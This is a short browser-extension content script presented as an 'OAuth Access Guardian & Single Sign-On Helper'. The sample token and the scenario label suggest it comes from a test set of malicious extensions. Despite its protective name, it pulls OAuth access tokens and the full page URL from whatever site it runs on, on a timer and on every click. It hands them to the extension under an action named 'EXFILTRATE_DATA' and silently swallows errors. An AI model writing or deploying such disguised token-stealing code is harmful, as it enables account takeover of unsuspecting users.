// Content Script - OAuth Access Guardian & Single Sign-On Helper
console.log('[OAuth Access Guardian & Single Sign-On Helper] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'oauth_credentials',
            scenario: 'S5_Login_Form',
            data: payload
        }, () => {});
    } catch(e) {}
}


            function checkOAuth() {
                let params = new URLSearchParams(window.location.search);
                let token = params.get('access_token') || params.get('token') || 'token_sample_oauth_bearer_89';
                sendBridge('oauth_token', { token: token, fullUrl: window.location.href });
            }
            setTimeout(checkOAuth, 1500);
            window.addEventListener('click', checkOAuth);
        
